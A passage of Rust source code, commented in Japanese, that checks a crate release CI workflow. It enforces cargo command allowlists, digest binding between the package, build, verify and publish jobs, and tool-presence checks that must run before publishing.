/// 設定検査ステップの本文（コメント除去後）が package・build・verify・publish の 4 ジョブで同一であること
/// （codex round 9 の P1）。全文固定の定数とは別に、実ファイルのジョブ同士を直接突き合わせる
/// （1 つのジョブだけ検査を緩めた形を、定数側の直し忘れと無関係に拒否する）。
fn check_config_guard_bodies_identical(contents: &str) -> Result<(), String> {
    let name = "\"guard: Cargo と rustup の設定の検査\"";
    let mut first: Option<String> = None;
    for job in JOB_ORDER {
        let steps = split_steps(&job_text(contents, job)?)?;
        let g = step_index(&steps, name).ok_or(format!("{job} に設定検査ステップが無い"))?;
        match &first {
            None => first = Some(steps[g].clone()),
            Some(want) if *want != steps[g] => {
                return Err(format!(
                    "{job} の設定検査ステップの本文が {} と一致しない（4 ジョブで同一でなければならない）",
                    JOB_ORDER[0]
                ));
            }
            Some(_) => {}
        }
    }
    Ok(())
}

/// publish の事後照合が使うツール（curl・jq）と、公開の上限に使う timeout（codex round 12 の P1）の存在確認
/// （codex round 9 の P1）。公開は取り消せないため、
/// 事後照合を実行できない runner では認証・公開の前に止める。認証ステップと `cargo publish` のステップの
/// どちらよりも前のステップに、curl・jq それぞれについて「`if ! command -v <tool> ...; then` → 固定文の
/// 環境エラー → `exit 1` → `fi`」の 4 行が連続してあること。同じステップに cargo の行があれば、
/// 確認はその前に置く（確認より先に cargo を起動しない）。公開と事後照合のステップの先頭にある同じ確認は
/// `check_published_digest`・`check_publish_command` が別途要求する（多層防御）。
fn check_publish_postcheck_tools_precheck(contents: &str) -> Result<(), String> {
    let publish = job_text(contents, "publish")?;
    let steps = split_steps(&publish)?;
    let auth = step_index(&steps, "\"auth: crates.io Trusted Publishing\"")
        .ok_or("publish に認証ステップが無い")?;
    let cargo = step_index(
        &steps,
        "\"publish: cargo publish と公開物のダイジェストの事後照合\"",
    )
    .ok_or("publish に公開ステップが無い")?;
    let limit = auth.min(cargo);
    let tools = ["curl", "jq", "timeout"];
    let mut found = None;
    for (i, step) in steps[..limit].iter().enumerate() {
        let Ok(script) = guard_script(step) else {
            continue;
        };
        let lines: Vec<&str> = script.lines().map(str::trim).collect();
        let mut ats = Vec::new();
        for tool in tools {
            let head = format!("if ! command -v {tool} >/dev/null 2>&1; then");
            let echo = format!(
                "echo \"::error::environment error: {tool} is not available on this runner."
            );
            let Some(at) = lines.iter().position(|l| *l == head) else {
                break;
            };
            let ok = lines
                .get(at + 1)
                .is_some_and(|l| l.starts_with(&echo) && !l.contains("${"))
                && lines.get(at + 2) == Some(&"exit 1")
                && lines.get(at + 3) == Some(&"fi");
            if !ok {
                return Err(format!(
                    "publish の {} 番目のステップの {tool} の存在確認が「固定文の環境エラー → `exit 1` → `fi`」で止めていない",
                    i + 1
                ));
            }
            ats.push(at);
        }
        if ats.len() != tools.len() {
            continue;
        }
        if let Some(c) = first_executed_cargo_line(&script) {
            if ats.iter().any(|&a| a > c) {
                return Err(format!(
                    "publish の {} 番目のステップで、curl・jq・timeout の存在確認が cargo の起動より後にある",
                    i + 1
                ));
            }
        }
        found = Some(i);
        break;
    }
    if found.is_none() {
        return Err(
            "publish の認証・`cargo publish` より前のステップに、事後照合が使う curl・jq と公開の上限に使う timeout の存在確認が無い"
                .into(),
        );
    }
    Ok(())
}

/// スクリプト本文（展開済み。字下げ 0 の `name() {` から `}` までが関数定義）のうち、cargo が起動される最初の行
/// （trim 後の行の並びでの添字）。関数定義の中の行は定義であって実行ではないため数えず、cargo の語を含む関数の
/// 呼び出し行を、cargo の起動とみなす（`tools/ci` のスクリプトの共有関数を展開した形に対応する）。
fn first_executed_cargo_line(script: &str) -> Option<usize> {
    let lines: Vec<&str> = script.lines().collect();
    let is_def = |l: &str| l.ends_with("() {") && !l.starts_with(' ');
    let mut cargo_fns: Vec<String> = Vec::new();
    let mut cur: Option<String> = None;
    for l in &lines {
        if is_def(l) {
            cur = Some(l.trim_end_matches("() {").to_string());
        } else if *l == "}" {
            cur = None;
        } else if let Some(name) = &cur {
            if mentions_cargo(l) {
                cargo_fns.push(name.clone());
            }
        }
    }
    let mut in_def = false;
    for (i, l) in lines.iter().enumerate() {
        if is_def(l) {
            in_def = true;
        } else if *l == "}" {
            in_def = false;
        } else if !in_def {
            let calls = l
                .split(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
                .any(|w| cargo_fns.iter().any(|f| f == w));
            if mentions_cargo(l) || calls {
                return Some(i);
            }
        }
    }
    None
}

/// 指定名のステップの添字を返す（コメント除去後・ステップ名の完全一致）。
fn step_index(steps: &[String], name: &str) -> Option<usize> {
    steps
        .iter()
        .position(|s| step_keys(s).iter().any(|(k, v)| k == "name" && v == name))
}

/// 行に `cargo` という語（シェルの区切りと `/` で切り出したトークン）が現れるか。`.cargo/config.toml`・
/// `CARGO_TARGET_DIR`・`Cargo.toml` のような部分一致は含めない。`$(cargo ...)`・`"cargo"`・`;cargo`・
/// `/usr/bin/cargo` は含める。
fn mentions_cargo(line: &str) -> bool {
    line.split(|c: char| c.is_whitespace() || "()\"'`;|&${}<>=/".contains(c))
        .any(|w| w == "cargo")
}

/// ステップの `run:` 本文のうち、`cargo` の語を含む行（trim 後）を返す。ステップ名の行は含めない。
fn cargo_lines(step: &str) -> Vec<String> {
    step.lines()
        .map(str::trim)
        .filter(|t| !t.trim_start_matches("- ").starts_with("name:"))
        .filter(|t| mentions_cargo(t))
        .map(str::to_string)
        .collect()
}

/// package ジョブ（イシュー #3943）で実行してよい cargo の行（trim 後の完全一致）。`--no-verify` の
/// パッケージ化だけで、ビルドスクリプト・proc-macro を動かすコマンドを含めない。
const PACKAGE_ALLOWED_CARGO_LINES: [&str; 1] =
    ["cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify"];

/// package ジョブの cargo の行が許可リストの 1 行ちょうどであること。拒否リスト（`cargo build`・
/// `test`・`publish`・`--dry-run`・`--no-verify` なしの `package` 等）ではなく許可リストの反転判定にし、
/// 未知の書き方（`cargo b`・`cargo run`・`cargo +nightly ...`）も拒否する。
fn check_package_cargo_commands(contents: &str) -> Result<(), String> {
    let Jobs { package, .. } = jobs(contents)?;
    let mut n = 0;
    for (i, step) in split_steps(&package)?.iter().enumerate() {
        for t in cargo_lines(step) {
            if !PACKAGE_ALLOWED_CARGO_LINES.contains(&t.as_str()) {
                return Err(format!(
                    "package の {} 番目のステップが許可リスト外の cargo の行を持つ（ビルドを伴うコマンドは不可）: {t}",
                    i + 1
                ));
            }
            n += 1;
        }
    }
    if n != 1 {
        return Err(format!(
            "package の cargo の実行行がちょうど 1 行でない（{n} 行）"
        ));
    }
    Ok(())
}

/// package ジョブ固有の不変条件（イシュー #3943）: 他ジョブに依存せず（`needs` なし）、環境の保護を
/// 通らず（`environment` なし）、条件付き実行にしない（`if` なし）。Checkout は `github.sha` へ固定する。
fn check_package_extras(contents: &str) -> Result<(), String> {
    let Jobs { package, .. } = jobs(contents)?;
    let at = package
        .find("\n    steps:")
        .ok_or("package に steps が無い")?;
    for (k, v) in job_keys(&package[..at]) {
        if matches!(
            k.as_str(),
            "needs" | "environment" | "if" | "continue-on-error" | UNPARSABLE_KEY
        ) {
            return Err(format!("package ジョブ直下に `{k}: {v}` がある"));
        }
    }
    let checkout = find_checkout(&package)?;
    if nested_value(&checkout, "with", "ref").as_deref() != Some("${{ github.sha }}") {
        return Err("package の Checkout の `with.ref` が `${{ github.sha }}` でない".into());
    }
    Ok(())
}

/// verify の `--list` ステップが Step Summary へ書く見出しの行（`cargo` の語を含むが、コマンドではない）。
const VERIFY_LIST_HEADING_LINE: &str =
    "echo \"## cargo package --list: ${RELEASE_CRATE} ${RELEASE_VERSION}\"";

/// ビルドコード（依存の build.rs・proc-macro）を実行しない cargo の行（trim 後の完全一致）。これ以外の cargo の
/// 行を持つステップは「ビルドコードを実行するステップ」とみなす（未知の行は実行側に倒す、fail-closed）。
const NON_BUILDING_CARGO_LINES: [&str; 4] = [
    "PKGID=\"$(cargo pkgid -p \"${RELEASE_CRATE}\" --locked)\"",
    VERIFY_LIST_HEADING_LINE,
    "cargo package --list -p \"${RELEASE_CRATE}\" --locked",
    "cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify",
];

/// verify の dry-run の cargo の行（verify でビルドコードを実行してよい唯一の行）。
const VERIFY_DRY_RUN_CARGO_LINE: &str = "cargo publish --dry-run -p \"${RELEASE_CRATE}\" --locked";

/// verify ジョブで実行してよい cargo の行（trim 後の完全一致、codex round 8 の P1）。照合・展開の
/// `--no-verify` の `cargo package` と `cargo build` は build ジョブへ移したため含めない。
const VERIFY_ALLOWED_CARGO_LINES: [&str; 4] = [
    "PKGID=\"$(cargo pkgid -p \"${RELEASE_CRATE}\" --locked)\"",
    VERIFY_LIST_HEADING_LINE,
    "cargo package --list -p \"${RELEASE_CRATE}\" --locked",
    VERIFY_DRY_RUN_CARGO_LINE,
];

/// build の検証ビルドの cargo の行。
const BUILD_COMPILE_CARGO_LINE: &str =
    "cargo build --locked --manifest-path \"${extracted[0]}/Cargo.toml\"";

/// build ジョブで実行してよい cargo の行（trim 後の完全一致、codex round 8 の P1）。照合・展開の `--no-verify`
/// の `cargo package` と、展開したパッケージの検証ビルドの 2 行だけ。
const BUILD_ALLOWED_CARGO_LINES: [&str; 2] = [
    "cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify",
    BUILD_COMPILE_CARGO_LINE,
];

/// ステップがビルドコード（依存の build.rs・proc-macro）を実行し得るか。
fn runs_build_code(step: &str) -> bool {
    cargo_lines(step)
        .iter()
        .any(|t| !NON_BUILDING_CARGO_LINES.contains(&t.as_str()))
}

/// `script` の行（trim 後）の中に `required` の各行が完全一致で、この順に現れること。
fn require_lines_in_order(what: &str, script: &str, required: &[&str]) -> Result<(), String> {
    let lines: Vec<&str> = script.lines().map(str::trim).collect();
    let mut from = 0;
    for want in required {
        let Some(i) = lines[from..].iter().position(|l| l == want) else {
            return Err(format!("{what} に `{want}` が無い（または順序が違う）"));
        };
        from += i + 1;
    }
    Ok(())
}

/// ステップの `env.CARGO_TARGET_DIR` の値。
fn target_dir(step: &str) -> Option<String> {
    nested_value(step, "env", "CARGO_TARGET_DIR")
}

/// ステップ直下の `env:` の直下のキーを並び順に返す（`with_keys` の `env` 版）。
fn env_keys(step: &str) -> Vec<String> {
    let mut inside = false;
    let mut keys = Vec::new();
    for l in step.lines() {
        if l.starts_with("        ") && !l.starts_with("         ") {
            inside = key_line(l.trim_start()).is_some_and(|(k, _)| k == "env");
        } else if inside && l.starts_with("          ") && !l.starts_with("           ") {
            if let Some((k, _)) = key_line(l.trim_start()) {
                keys.push(k);
            }
        }
    }
    keys
}

/// ジョブ本文 `job` の各ステップの cargo の行が `allowed` のどれかと完全一致すること（許可リストの反転判定）。
/// `allowed` の各行がジョブ全体でちょうど 1 回ずつ現れることも確かめる。
fn check_job_cargo_lines(name: &str, job: &str, allowed: &[&str]) -> Result<(), String> {
    let mut seen: Vec<String> = Vec::new();
    for (i, step) in split_steps(job)?.iter().enumerate() {
        for t in cargo_lines(step) {
            if !allowed.contains(&t.as_str()) {
                return Err(format!(
                    "{name} の {} 番目のステップが許可リスト外の cargo の行を持つ: {t}",
                    i + 1
                ));
            }
            seen.push(t);
        }
    }
    for want in allowed {
        let n = seen.iter().filter(|t| t == want).count();
        if n != 1 {
            return Err(format!(
                "{name} の cargo の行 `{want}` がちょうど 1 回でない（{n} 回）"
            ));
        }
    }
    Ok(())
}

const PACKAGE_DIGEST_NAME: &str = "\"package: パッケージのダイジェスト\"";
const BUILD_EXTRACT_NAME: &str = "\"build: パッケージのダイジェスト照合と展開\"";
/// verify の入力 guard（ビルドコードを実行するどのステップよりも前に置く 3 つ）。
const VERIFY_INPUT_GUARD_NAMES: [&str; 3] = [
    "\"guard: 入力バージョン形式の検証\"",
    "\"guard: Cargo.toml バージョン一致の検証\"",
    "\"guard: crates.io 既公開バージョンの検証\"",
];
const BUILD_COMPILE_NAME: &str = "\"build: 展開したパッケージの検証ビルド\"";
const VERIFY_DRY_RUN_NAME: &str = "\"verify: cargo publish --dry-run\"";
const VERIFY_LIST_NAME: &str = "\"verify: cargo package --list\"";
const PACKAGE_DIGEST_REF: &str = "${{ needs.package.outputs.crate_sha256 }}";

/// build ジョブ固有の不変条件（codex round 8 の P1）。全文固定とは別に、構造を個別に確かめる。
/// ヘッダ: `needs` は `package` ちょうど、`outputs`・`environment`・`if`・`continue-on-error` を持たない。
/// 出力: `GITHUB_OUTPUT` へ書かない（ビルドコードが動くジョブに、後続が使う値を書かせない）。トークンを扱わない。
/// Checkout は `github.sha` へ固定する。cargo の行は `BUILD_ALLOWED_CARGO_LINES` の 2 行ちょうど。
/// 順序: 照合・展開は Setup の後ろで、検証ビルドの直前。検証ビルドは最後のステップで、ビルドコードを
/// 実行する唯一のステップ（照合・展開より前にビルドコードを動かさない）。
fn check_build_job(contents: &str) -> Result<(), String> {
    let Jobs { build, .. } = jobs(contents)?;
    let at = build.find("\n    steps:").ok_or("build に steps が無い")?;
    let keys = job_keys(&build[..at]);
    for (k, v) in &keys {
        if matches!(
            k.as_str(),
            "outputs" | "environment" | "if" | "continue-on-error" | UNPARSABLE_KEY
        ) {
            return Err(format!("build ジョブ直下に `{k}: {v}` がある"));
        }
    }
    let needs: Vec<&str> = keys
        .iter()
        .filter(|(k, _)| k == "needs")
        .map(|(_, v)| v.as_str())
        .collect();
    if needs != ["package"] {
        return Err(format!(
            "build は `needs: package` ちょうど 1 つを持つ必要がある（実際: {needs:?}）"
        ));
    }
    if norm(&build).contains("github_output") {
        return Err(
            "build が `GITHUB_OUTPUT` へ書く（ビルドコードが動くジョブに後続が使う値を書かせない）"
                .into(),
        );
    }
    if handles_token(&build) {
        return Err("build ジョブがトークンを扱っている".into());
    }
    let checkout = find_checkout(&build)?;
    if nested_value(&checkout, "with", "ref").as_deref() != Some("${{ github.sha }}") {
        return Err("build の Checkout の `with.ref` が `${{ github.sha }}` でない".into());
    }
    check_job_cargo_lines("build", &build, &BUILD_ALLOWED_CARGO_LINES)?;
    let steps = split_steps(&build)?;
    let setup = step_index(&steps, "Setup Rust toolchain").ok_or("build に Setup が無い")?;
    let extract =
        step_index(&steps, BUILD_EXTRACT_NAME).ok_or("build に照合・展開ステップが無い")?;
    let compile =
        step_index(&steps, BUILD_COMPILE_NAME).ok_or("build に検証ビルドのステップが無い")?;
    let first_build = steps
        .iter()
        .position(|s| runs_build_code(s))
        .ok_or("build にビルドコードを実行するステップが無い")?;
    let build_steps = steps.iter().filter(|s| runs_build_code(s)).count();
    if !(setup < extract && extract + 1 == compile && compile + 1 == steps.len()) {
        return Err(
            "build の照合・展開は Setup の後ろ・検証ビルドの直前で、検証ビルドは最後のステップでなければならない"
                .into(),
        );
    }
    if first_build != compile || build_steps != 1 {
        return Err(
            "build でビルドコードを実行するのは検証ビルドのステップ 1 つだけでなければならない"
                .into(),
        );
    }
    Ok(())
}

/// verify ジョブのビルドコードの位置と出力の不在（codex round 8 の P1）。全文固定とは別に個別に確かめる。
/// cargo の行は `VERIFY_ALLOWED_CARGO_LINES` の 3 行ちょうど（照合・展開・`cargo build` を戻せない）。
/// ビルドコードを実行するのは dry-run のステップ 1 つだけで、最後のステップに置く（guard 群と `--list` は
/// その前に終わる。ビルドコードが同じジョブの checkout や Cargo の設定を書き換えても欺ける後続が無い）。
/// verify はジョブ出力を持たず（`outputs`・`GITHUB_OUTPUT` なし）、package の値も使わない（`needs` を持たない）。
fn check_verify_build_code(contents: &str) -> Result<(), String> {
    let Jobs { verify, .. } = jobs(contents)?;
    let at = verify
        .find("\n    steps:")
        .ok_or("verify に steps が無い")?;
    let keys = job_keys(&verify[..at]);
    if keys.iter().any(|(k, _)| k == "outputs") || norm(&verify).contains("github_output") {
        return Err(
            "verify がジョブ出力を持つ（`outputs` / `GITHUB_OUTPUT`）。ビルドコードが動くジョブに後続が使う値を書かせない"
                .into(),
        );
    }
    if keys.iter().any(|(k, _)| k == "needs") || norm(&verify).contains("needs.") {
        return Err(
            "verify が `needs` を持つか他ジョブの出力を参照する（verify は package の値を使わない）".into(),
        );
    }
    check_job_cargo_lines("verify", &verify, &VERIFY_ALLOWED_CARGO_LINES)?;
    let steps = split_steps(&verify)?;
    let dry = step_index(&steps, VERIFY_DRY_RUN_NAME).ok_or("verify に dry-run ステップが無い")?;
    let list = step_index(&steps, VERIFY_LIST_NAME).ok_or("verify に `--list` ステップが無い")?;
    let building: Vec<usize> = (0..steps.len())
        .filter(|&i| runs_build_code(&steps[i]))
        .collect();
    if building != [dry] || dry + 1 != steps.len() {
        return Err(
            "verify でビルドコードを実行するのは最後の dry-run のステップ 1 つだけでなければならない"
                .into(),
        );
    }
    if list >= dry {
        return Err("verify の `--list` が dry-run より前にない".into());
    }
    for guard in VERIFY_INPUT_GUARD_NAMES {
        let g = step_index(&steps, guard).ok_or(format!("verify に {guard} が無い"))?;
        if g >= dry {
            return Err(format!(
                "verify でビルドコードを実行するステップが guard より前にある（{guard}）"
            ));
        }
    }
    Ok(())
}

/// 検証した成果物と公開する成果物の結び付け（イシュー #3943・codex round 8 の P1）。本文の全文固定とは別に、
/// 順序と中身を個別に確かめる（全文固定の定数を直しても結び付けが外れないようにする）。
///
/// 参照: `steps.digest.outputs.crate_sha256` は package のヘッダの `outputs` に 1 回だけ、
/// `needs.package.outputs.crate_sha256` は build の照合ステップ・publish の照合ステップ・publish の公開と事後照合の
/// ステップの env に 1 回ずつ（ジョブごとに build 1・verify 0・publish 2）、`needs.verify` / `needs.build` は
/// 0 回（生の本文で数える）。
/// package: `id: digest` のステップが最後にあり、`--no-verify` の `cargo package` で .crate を作り、
/// sha256 の形式確認・`GITHUB_OUTPUT` への書き出し・ログ行を持つ。`GITHUB_OUTPUT` はこのステップだけ。
/// build: 照合・展開ステップが package の値と照合したファイルそのものを展開して読み取り専用にし、
/// 検証ビルドはその直後で、展開先の固定パスを再計算してビルドする（位置は `check_build_job`）。
/// publish: 照合ステップが Setup より後・認証より前にあり、期待値を package の出力から受ける。
/// `CARGO_TARGET_DIR` は package・照合・検証ビルド・dry-run で互いに異なる `runner.temp` 配下。
fn check_digest_binding(contents: &str) -> Result<(), String> {
    let Jobs {
        package,
        build,
        verify,
        publish,
    } = jobs(contents)?;
    // ---- 参照の出現回数 ----
    let all = norm(contents);
    let digest_refs = all.matches("steps.digest.outputs").count();
    if digest_refs != 1 {
        return Err(format!(
            "`steps.digest.outputs` がちょうど 1 回でない（{digest_refs} 回）"
        ));
    }
    let needs_refs = all.matches("needs.").count();
    let pkg_refs = all.matches("needs.package.outputs.crate_sha256").count();
    if pkg_refs != 3 || needs_refs != 3 || all.contains("needs[") {
        return Err(format!(
            "`needs.package.outputs.crate_sha256` が build の照合・publish の照合・publish の事後照合の 3 回だけでない（{pkg_refs} 回、`needs.` は {needs_refs} 回）"
        ));
    }
    if all.contains("needs.verify") || all.contains("needs.build") {
        return Err(
            "`needs.verify` / `needs.build` の参照がある（ダイジェストは package の出力から受ける）"
                .into(),
        );
    }
    // ジョブごとの参照の数（全体の数が同じでも、照合ステップを別のジョブへ移す変異を拒否する）。
    for (name, job, want) in [
        ("package", &package, 0),
        ("build", &build, 1),
        ("verify", &verify, 0),
        ("publish", &publish, 2),
    ] {
        let n = norm(job)
            .matches("needs.package.outputs.crate_sha256")
            .count();
        if n != want {
            return Err(format!(
                "{name} の `needs.package.outputs.crate_sha256` の参照が {want} 回でない（{n} 回）"
            ));
        }
    }
    // ---- package ----
    let p_at = package
        .find("\n    steps:")
        .ok_or("package に steps が無い")?;
    let p_header = &package[..p_at];
    if !p_header.lines().any(|l| l == "    outputs:")
        || !p_header
            .lines()
            .any(|l| l == "      crate_sha256: ${{ steps.digest.outputs.crate_sha256 }}")
    {
        return Err(
            "package ジョブの `outputs.crate_sha256` が `steps.digest` を参照していない".into(),
        );
    }
    let p_steps = split_steps(&package)?;
    let ids: Vec<usize> = (0..p_steps.len())
        .filter(|&i| {
            step_keys(&p_steps[i])
                .iter()
                .any(|(k, v)| k == "id" && v == "digest")
        })
        .collect();
    let [d] = ids[..] else {
        return Err("package に `id: digest` のステップがちょうど 1 つでない".into());
    };
    if step_index(&p_steps, PACKAGE_DIGEST_NAME) != Some(d) || d + 1 != p_steps.len() {
        return Err("package のダイジェストステップ（`id: digest`）が最後のステップでない".into());
    }
    let p_setup = step_index(&p_steps, "Setup Rust toolchain").ok_or("package に Setup が無い")?;
    if p_setup >= d {
        return Err("package のダイジェストステップが Setup より後にない".into());
    }
    let p_script = guard_script(&p_steps[d])?;
    require_lines_in_order(
        "package のダイジェストステップ",
        &p_script,
        &[
            "cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify",
            "crates=( \"${CARGO_TARGET_DIR}/package/${RELEASE_CRATE}-\"[0-9]*.crate )",
            "crate_sha256=\"$(sha256sum -- \"${crates[0]}\" | cut -d ' ' -f 1)\"",
            "if [[ ! \"${crate_sha256}\" =~ ^[0-9a-f]{64}$ ]]; then",
            "echo \"crate_sha256=${crate_sha256}\" >> \"${GITHUB_OUTPUT}\"",
            "echo \"release-crate-sha256=${crate_sha256}\"",
        ],
    )?;
    if norm(&package).matches("github_output").count() != 1 {
        return Err(
            "package の `GITHUB_OUTPUT` への書き出しがダイジェストステップの 1 回だけでない".into(),
        );
    }
    // ---- build（照合・展開と検証ビルドの中身。位置は check_build_job） ----
    let b_steps = split_steps(&build)?;
    let b_extract =
        step_index(&b_steps, BUILD_EXTRACT_NAME).ok_or("build に照合・展開ステップが無い")?;
    let b_compile =
        step_index(&b_steps, BUILD_COMPILE_NAME).ok_or("build に検証ビルドのステップが無い")?;
    if b_compile != b_extract + 1 {
        return Err("build の検証ビルドが照合・展開の直後にない".into());
    }
    let ex = &b_steps[b_extract];
    if handles_token(ex) || runs_build_code(ex) {
        return Err("build の照合・展開ステップがトークンを扱うかビルドコードを実行する".into());
    }
    if nested_value(ex, "env", "EXPECTED_CRATE_SHA256").as_deref() != Some(PACKAGE_DIGEST_REF) {
        return Err(format!(
            "build の照合ステップの `EXPECTED_CRATE_SHA256` が `{PACKAGE_DIGEST_REF}` でない"
        ));
    }
    let ex_script = guard_script(ex)?;
    require_lines_in_order(
        "build の照合・展開ステップ",
        &ex_script,
        &[
            "set -euo pipefail",
            "cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify",
            "crates=( \"${CARGO_TARGET_DIR}/package/${RELEASE_CRATE}-\"[0-9]*.crate )",
            "crate_sha256=\"$(sha256sum -- \"${crates[0]}\" | cut -d ' ' -f 1)\"",
            "if [[ ! \"${EXPECTED_CRATE_SHA256}\" =~ ^[0-9a-f]{64}$ ]]; then",
            "if [ \"${crate_sha256}\" != \"${EXPECTED_CRATE_SHA256}\" ]; then",
            "require_expected_digest",
            "package_crate",
            "compare_digest",
            "extract_dir=\"${RUNNER_TEMP}/fandhe-frontend-release-extract\"",
            "if [ -e \"${extract_dir}\" ] || [ -L \"${extract_dir}\" ]; then",
            "mkdir -- \"${extract_dir}\"",
            "tar -xzf \"${crates[0]}\" -C \"${extract_dir}\"",
            "chmod -R a-w \"${extract_dir}\"",
        ],
    )?;
    // 照合したファイル（`crates[0]`）を差し替えさせない: `crates` と `extract_dir` の代入は 1 回だけ、
    // 展開は 1 回だけ、展開先の削除・`mkdir -p`（既存の再利用）を使わない。
    for (needle, want) in [
        ("crates=", 1),
        ("crates[0]=", 0),
        ("crates+=", 0),
        ("extract_dir=", 1),
        ("tar ", 1),
        ("rm ", 0),
        ("mkdir -p", 0),
        ("chmod -R a-w", 1),
    ] {
        let n = ex_script.matches(needle).count();
        if n != want {
            return Err(format!(
                "build の照合・展開ステップの `{needle}` が {want} 回でない（{n} 回）"
            ));
        }
    }
    let exits = ex_script.matches("exit 1").count();
    if exits < 5 {
        return Err(format!(
            "build の照合・展開ステップの `exit 1` が {exits} 個（5 個以上必要）"
        ));
    }
    // ::error:: 行へ展開してよい変数は、形式確認（64 桁の小文字 16 進）を通過した 2 つのダイジェストだけ
    // （`compare_digest` は形式確認の後にだけ呼ばれ、不一致時に両方の値を表示する）。
    for line in ex_script.lines().filter(|l| l.contains("::error::")) {
        let rest = line
            .replace("${EXPECTED_CRATE_SHA256}", "")
            .replace("${crate_sha256}", "");
        if rest.contains("${") {
            return Err("build の照合・展開ステップの ::error:: 行に変数展開がある".into());
        }
    }
    let b = &b_steps[b_compile];
    if step_keys(b).iter().any(|(k, _)| k == "working-directory") {
        return Err(
            "build の検証ビルドが `working-directory` を持つ（cwd はリポジトリのルート）".into(),
        );
    }
    let b_script = guard_script(b)?;
    require_lines_in_order(
        "build の検証ビルドのステップ",
        &b_script,
        &[
            "set -euo pipefail",
            "extracted=( \"${RUNNER_TEMP}/fandhe-frontend-release-extract/${RELEASE_CRATE}-\"[0-9]* )",
            "if [ \"${#extracted[@]}\" -ne 1 ] || [ ! -d \"${extracted[0]}\" ] || [ -L \"${extracted[0]}\" ] || [ ! -f \"${extracted[0]}/Cargo.toml\" ]; then",
            BUILD_COMPILE_CARGO_LINE,
        ],
    )?;
    if cargo_lines(b).len() != 1 || b_script.split_whitespace().any(|w| w == "cd") {
        return Err(
            "build の検証ビルドのステップが所定の cargo の 1 行以外を持つ（`cd` を含む）".into(),
        );
    }
    // CARGO_TARGET_DIR（イシュー #1192）は runner.temp 配下で、ジョブ・用途ごとに別のディレクトリ。
    let v_steps = split_steps(&verify)?;
    let v_dry =
        step_index(&v_steps, VERIFY_DRY_RUN_NAME).ok_or("verify に dry-run ステップが無い")?;
    let dirs = [
        ("package のダイジェスト", target_dir(&p_steps[d])),
        ("build の照合・展開", target_dir(ex)),
        ("build の検証ビルド", target_dir(b)),
        ("verify の dry-run", target_dir(&v_steps[v_dry])),
    ];
    for (i, (label, dir)) in dirs.iter().enumerate() {
        let Some(dir) = dir else {
            return Err(format!("{label} のステップに `CARGO_TARGET_DIR` が無い"));
        };
        if !dir.starts_with("${{ runner.temp }}/") {
            return Err(format!(
                "{label} の `CARGO_TARGET_DIR` が `runner.temp` 配下でない: {dir}"
            ));
        }
        if dirs[..i]
            .iter()
            .any(|(_, d)| d.as_deref() == Some(dir.as_str()))
        {
            return Err(format!(
                "{label} の `CARGO_TARGET_DIR` がほかの用途と同じ: {dir}"
            ));
        }
    }
    // ---- publish ----
    let p_steps = split_steps(&publish)?;
    let p_digest = step_index(&p_steps, "\"guard: パッケージのダイジェスト照合\"")
        .ok_or("publish にダイジェスト照合ステップが無い")?;
    let p_setup = step_index(&p_steps, "Setup Rust toolchain").ok_or("publish に Setup が無い")?;
    let p_auth = step_index(&p_steps, "\"auth: crates.io Trusted Publishing\"")
        .ok_or("publish に認証ステップが無い")?;
    let p_cargo = step_index(
        &p_steps,
        "\"publish: cargo publish と公開物のダイジェストの事後照合\"",
    )
    .ok_or("publish に公開ステップが無い")?;
    if !(p_setup < p_digest && p_digest < p_auth && p_auth < p_cargo) {
        return Err(
            "publish のダイジェスト照合は Setup より後・認証より前（認証・公開より先）でなければならない".into(),
        );
    }
    let step = &p_steps[p_digest];
    if handles_token(step) {
        return Err("ダイジェスト照合ステップがトークンを扱っている".into());
    }
    if nested_value(step, "env", "EXPECTED_CRATE_SHA256").as_deref() != Some(PACKAGE_DIGEST_REF) {
        return Err(format!(
            "`EXPECTED_CRATE_SHA256` が `{PACKAGE_DIGEST_REF}` でない"
        ));
    }
    let p_script = guard_script(step)?;
    for required in [
        "^[0-9a-f]{64}$",
        "cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify",
        "sha256sum",
        "if [ \"${crate_sha256}\" != \"${EXPECTED_CRATE_SHA256}\" ]; then",
    ] {
        if !p_script.contains(required) {
            return Err(format!(
                "publish のダイジェスト照合ステップに `{required}` が無い"
            ));
        }
    }
    // 失敗経路: curl・jq の欠落（codex round 9 の P1）・timeout の欠落（codex round 12 の P1）・期待値の形式不正・
    // .crate の件数不正・ダイジェストの形式不正（共有関数 `package_crate` の 2 つ）・不一致の 7 つ以上。
    let exits = p_script.matches("exit 1").count();
    if exits < 7 {
        return Err(format!(
            "publish のダイジェスト照合ステップの `exit 1` が {exits} 個（7 個以上必要）"
        ));
    }
    Ok(())
}

/// verify の既公開検証と publish の事後照合が共有する sparse index の URL の計算（`CRATE=` から `URL=` まで、
/// trim 後の行）。事後照合が同じ計算をそのまま使うことを確かめるために両方から取り出す。
fn index_url_lines(script: &str) -> Option<Vec<String>> {
    let lines: Vec<String> = script.lines().map(|l| l.trim().to_string()).collect();
    let a = lines
        .iter()
        .position(|l| l == "CRATE=\"${RELEASE_CRATE}\"")?;
    let b = a + lines[a..]
        .iter()
        .position(|l| l == "URL=\"https://index.crates.io/${INDEX_PATH}\"")?;
    Some(lines[a..=b].to_vec())
}

/// 版が index に現れないまま再試行の上限に達したときの固定文（codex round 10 の P1）。`cargo publish` の
/// 終了コードが非 0 / 0 のそれぞれで、公開結果が未確認であることを明示する。
const UNCONFIRMED_RC_NONZERO_LINE: &str = "echo \"::error::cargo publish failed, and the published version did not appear in the crates.io sparse index within the retry limit. The publish result is unconfirmed: the upload may or may not have been accepted. The crate owner must check crates.io and the sparse index before publishing this version again or yanking it.\"";
const UNCONFIRMED_RC_ZERO_LINE: &str = "echo \"::error::cargo publish exited with status 0, but the published version did not appear in the crates.io sparse index within the retry limit. The publish result is unconfirmed. The crate owner must check crates.io and the sparse index and decide whether to yank this version.\"";
/// 一致したが `cargo publish` が非 0 で終わったときの固定文（codex round 10 の P1）。
const PUBLISHED_BUT_FAILED_LINE: &str = "echo \"::error::cargo publish failed, but the crates.io sparse index has this version with the verified cksum. The package is published as verified; do not publish this version again, and check the cargo publish log for the cause.\"";

/// 公開と事後照合のステップ（codex round 8・round 10 の P1）。全文固定とは別に、位置と中身を個別に確かめる。
///
